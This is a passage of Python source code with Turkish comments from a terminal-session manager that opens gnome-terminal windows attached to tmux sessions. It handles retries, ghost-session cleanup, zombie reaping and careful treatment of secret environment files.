        if kwargs.get("cli") == "ucli":
            from . import ucli_cost
            ucli_cost.release(name)     # kuru koşuda ayrılan günlük tavan payı (asıl açılış yeniden ayırır)
    return ""


def _launch_gnome_terminal(name: str, cwd: str, window_cmd: str, env: dict) -> bool:
    """Fire-and-forget bir `gnome-terminal --window` çağrısı — spawn_session'ın ilk
    denemesi VE `_fallback_watchdog`'un retry'ları AYNI fonksiyonu kullanır (tmux
    tarafındaki `-A` idempotency'si sayesinde retry güvenli: session zaten varsa
    yeni bir CLI proc'u başlatmaz, sadece yeni bir pencere/client bağlar).

    `Popen` başarısız olursa (FileNotFoundError/OSError — binary silinmiş, izin
    sorunu vb.; normalde spawn_session zaten binary'nin varlığını ÖNCEDEN kontrol
    ediyor, bu sadece TOCTOU/nadir edge-case içindir) exception YUKARI SIZDIRILMAZ —
    çağıran (spawn_session/_fallback_watchdog) her durumda gerçek sonucu
    `tmux_has_session()` pollingiyle belirliyor, burada sadece False dönüp devam
    etmesi yeterli.

    TBD#409: pencere `settings.spawn_desktop` masaüstünde DOĞRUDAN açılır (başlangıç bildirimi,
    `startup_desktop.startup_env`); uygulanamazsa eskisi gibi bakılan masaüstünde açılır."""
    from .startup_desktop import startup_env
    env = startup_env(env, name)
    try:
        proc = subprocess.Popen(
            # --geometry: GNOME Terminal'in profil varsayılanı bu makinede 500
            # sütun × 24 satır'a değişmiş (ne zaman/nasıl bilinmiyor) — verilmezse
            # HER yeni pencere onu miras alıyordu, tmux'un history_size'ı (satır
            # sayacı) bu yüzden neredeyse hiç artmıyordu (az satıra çok metin
            # sığıyor) → mobil panelde "0/2000 satır" yanılgısı (TODO.md 2026-09-27/
            # 2026-09-29). Profilden BAĞIMSIZ garanti eden kalıcı fix budur; eski
            # ~99×24 normuna yakın, biraz daha ferah bir değer.
            ["gnome-terminal", "--window", f"--title={name}",
             f"--working-directory={cwd}", "--geometry=100x30",
             "--", "bash", "-c", window_cmd],
            env=env,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
    except OSError:
        return False
    # gnome-terminal client proc'u pencereyi server'a bildirip hemen çıkar (fire-and-forget).
    # .wait() hiç çağrılmazsa zombie olarak kalır — uzun yaşayan web server'da (py/cops web)
    # her spawn'da bir tane birikir; 2026-08-25'te saatlerce ayakta kalmış bir web server'da
    # bu birikim yeni pencere açma güvenilirliğini SESSİZCE düşürdüğü canlı olarak doğrulandı
    # (taze restart edilen AYNI process anında düzeliyordu). Global SIGCHLD=SIG_IGN YAPMA —
    # layout.py'nin subprocess.run(wmctrl/xdotool) çağrılarının exit code/output'unu bozar;
    # bunun yerine sadece BU child'ı arka planda reap et.
    threading.Thread(target=proc.wait, daemon=True).start()
    return True


# Rust eşi `cops_providers::spawn_exec::claim_name`.
_NAME_TAKEN = ("'{name}' adlı tmux oturumu zaten açık; panelin bıraktığı boş oturum olduğu kesin değil, dokunulmadı. "
               "Oturumu kapatın (`tmux -L cops`) ya da başka bir ad seçin")


def _reclaim_ghost_session(name: str, cli: str) -> None:
    """PROC-03: CLI'si çıkmış, `exec bash`le canlı kalan tmux oturumu (`tmux_ghost_session`) adı rehin tutar: `-A`
    ona bağlanır, CLI başlamaz, panelden ne start ne stop çalışır. Spawn'dan ÖNCE kapatılır. Ekran metni sır taşıyabilir:
    diag.log'a HİÇ girmez, yalnız boş olmayan satır ve karakter sayısı yazılır. `shell` sağlayıcısı HARİÇ (orada CLI'nin
    kendisi bash). Fırlatmaz."""
    if cli == "shell":
        return
    try:
        from .tmux_backend import strip_ansi, tmux_capture, tmux_ghost_session, tmux_kill_session
        if not tmux_available() or not tmux_ghost_session(name):
            return
        screen = strip_ansi(tmux_capture(name, lines=40) or "")
        kept = [ln for ln in screen.splitlines() if ln.strip()]
        tmux_kill_session(name)
        diag_log("spawn_ghost_reclaimed", name=name, cli=cli, screen_lines=len(kept),
                 screen_chars=len("\n".join(kept)))
    except Exception as e:     # hayalet temizliği spawn'ı ASLA engellemesin
        diag_log("spawn_ghost_reclaim_error", name=name, error=str(e)[:200])


def _window_titled(name: str, display: str) -> bool:
    """Bu başlıkta (tam eşleşme) bir pencere var mı (`wmctrl -l`). Okunamazsa False (eski davranış: yeniden dene)."""
    if not display:
        return False
    try:
        r = subprocess.run(["wmctrl", "-l"], env=dict(os.environ, DISPLAY=display), capture_output=True,
                           text=True, encoding="utf-8", errors="replace", timeout=3)
    except (OSError, ValueError, subprocess.SubprocessError):
        return False
    if r.returncode != 0:
        return False
    for ln in r.stdout.splitlines():
        parts = ln.split(None, 3)
        if len(parts) == 4 and parts[3] == name:
            return True
    return False


def _fallback_watchdog(name: str, cwd: str, inner: str, env: dict, window_cmd: str,
                       env_file: "Optional[_SpawnEnvFile]" = None, once: str = "") -> None:
    """`_run_fallback_watchdog` + nasıl biterse bitsin sır ortam dosyasının temizliği (NP-7)."""
    try:
        _run_fallback_watchdog(name, cwd, inner, env, window_cmd, env_file, once)
    finally:
        _drop_spawn_env(env_file)


def _run_fallback_watchdog(name: str, cwd: str, inner: str, env: dict, window_cmd: str,
                           env_file: "Optional[_SpawnEnvFile]" = None, once: str = "") -> None:
    """İlk gnome-terminal denemesi (spawn_session'da zaten atıldı) tmux session'ı
    getirmezse, aynı komutu FALLBACK_RETRY_COUNT kez daha dener (ara sıra tek
    seferlik D-Bus flake'i çoğunlukla bir sonraki denemede geçer — 2026-08-28
    canlı doğrulandı, reboot sonrası taze bir gnome-terminal-server'da bile
    tekrarladı). Hepsi de başarısız olursa ANCAK O ZAMAN gnome-terminal'siz
    doğrudan headless tmux'a düşer.

    S4 (TODO 248): `env_file` varsa her yeniden açılıştan hemen önce sır ortam dosyası geri yazılır (ilk kabuk onu
    yükleyip silmiş olabilir); yazılamazsa bekçi açmadan biter, sır komut satırına düşmez."""
    for attempt in range(FALLBACK_RETRY_COUNT + 1):
        deadline = time.monotonic() + FALLBACK_ATTEMPT_WAIT_SECONDS
        while time.monotonic() < deadline:
            if tmux_has_session(name):
                if attempt > 0:
                    diag_log("spawn_retry_succeeded", name=name, cwd=cwd, attempt=attempt)
                return  # gnome-terminal (bu denemede ya da önceki bir çağrıda) başardı
            time.sleep(0.5)
        if attempt < FALLBACK_RETRY_COUNT:
            # 27 Kas (done20261127): yük altında ilk pencere 4 sn'de oturumu kuramadı, tekrar deneme İKİNCİ pencere
            # açtı, ikisi de aynı oturuma bağlandı. Bu adlı pencere zaten açıksa yeni pencere açılmaz, beklenir.
            if _window_titled(name, env.get("DISPLAY") or ""):
                diag_log("spawn_retry_window_exists", name=name, cwd=cwd, attempt=attempt + 1)
                continue
            diag_log("spawn_retry", name=name, cwd=cwd, attempt=attempt + 1)
            if not _restore_spawn_env(env_file, name, cwd, attempt + 1):
                return
            _release_dead_spawn_once(once)
            try:
                launched = _launch_gnome_terminal(name, cwd, window_cmd, env)
            except ValueError as e:     # argv/ortam reddi: bekçi biter (yedek de aynı girdiyi taşır). Metin değer içerebilir: yalnız sınıf adı
                diag_log("spawn_retry_launch_error", name=name, cwd=cwd, attempt=attempt + 1, error=type(e).__name__)
                return
            if not launched:
                diag_log("spawn_retry_launch_failed", name=name, cwd=cwd, attempt=attempt + 1)
    if tmux_has_session(name):
        return
    if not _restore_spawn_env(env_file, name, cwd, FALLBACK_RETRY_COUNT + 1):
        return
    _release_dead_spawn_once(once)     # geç açılan pencerelerden biri tek istemci olarak bağlanabilsin
    ok = tmux_spawn_direct(name, cwd, inner, env)
    diag_log("spawn_fallback_used", name=name, cwd=cwd, ok=ok)


# Pencere kabuğunun kuyruğu (sahip 21 Ara): komut BAŞARIYLA bitince pencere kapanır. Eskiden `; exec bash` idi: CLI
# `/exit`le, kredi bitince ya da cops dışında bitince tmux istemcisi döner, pencere çıplak bash isteminde açık kalırdı.
# tmux istemcisi oturum bittiğinde/ayrıldığında 0 döner; sıfırdan farklı = tmux'un kendisi açılamadı, hata görünsün
# diye kabuk açılır (tmux'suz yedekte CLI'nin hata kodu). `;` hedefin hemen ardında kalır: `find_outer_bash_pids`
# iğneleri (`attach-session -t X;`) eski ve yeni pencereyi birlikte bulur. Rust eşi `cops_providers::spawn::WINDOW_TAIL`.
WINDOW_TAIL = "; [ $? -eq 0 ] || exec bash"


def open_window(name: str, cwd: str, display: Optional[str] = None) -> bool:
    """Var olan (headless/windowless) bir tmux-backed session'a YENİ bir
    gnome-terminal penceresi bağla — CLI'ı yeniden başlatmadan, dup riski olmadan.
    `saseppr20260828_2` gibi sessiz-fallback sonrası kullanıcının tek tıkla telafi
    etmesi için (2026-08-28). Session yoksa False döner — çağıran önce
    `tmux_has_session`/`is_tmux_backed` ile doğrulamış olmalı."""
    if not tmux_has_session(name):
        return False
    if display is None:
        display = detect_display()
    env = {k: v for k, v in os.environ.items() if not k.startswith(("CLAUDE", "GEMINI", "ANTIGRAVITY"))}
    env["DISPLAY"] = display
    window_cmd = f"{tmux_attach_shell_fragment(name)}{WINDOW_TAIL}"
    return _launch_gnome_terminal(name, cwd, window_cmd, env)


def open_mirror_window(host: str, name: str, port: int, display: Optional[str] = None) -> bool:
    """`cops watch <host>:<ad>` çalıştıran YENİ bir gnome-terminal penceresi (TBD#74 Faz 2): bir
    (uzak) session'ın terminalini bu makinenin masaüstünde canlı, salt-okunur gösterir. `open_window`
    gibi tmux'a BAĞLANMAZ (mirror bir tmux client değil, pane'i yeniden boyutlandırmaz).

    Pencere, görüntüleyici HATAYLA çıkarsa (python çöktü, `--port` yanlış...) açık kalır ve kodu
    gösterir; `q` ile normal çıkışta (kod 0) kapanır. Env: `CLAUDE*` süpürmesi `CLAUDEOPS_DIR`'ı da
    atar, oysa görüntüleyici token'ı AYNI panelin dizininden okumalı (izole test panellerinde canlı
    token'a düşmesin diye), o yüzden açıkça geri konur. `--port` her zaman bu panelin portu."""
    if display is None:
        display = detect_display()
    env = {k: v for k, v in os.environ.items() if not k.startswith(("CLAUDE", "GEMINI", "ANTIGRAVITY"))}
    env["DISPLAY"] = display
    env["CLAUDEOPS_DIR"] = CLAUDEOPS_DIR
    spec = f"{host}:{name}"
    cmd = shlex.join([os.path.join(REPO_DIR, "py", "cops"), "watch", spec, "--port", str(port)])
    window_cmd = (f'{cmd}; rc=$?; if [ "$rc" -ne 0 ]; then echo; echo "cops watch çıkış kodu: $rc"; '
                  f'read -r -p "Kapatmak için Enter... " _; fi')
    return _launch_gnome_terminal(spec, str(Path.home()), window_cmd, env)
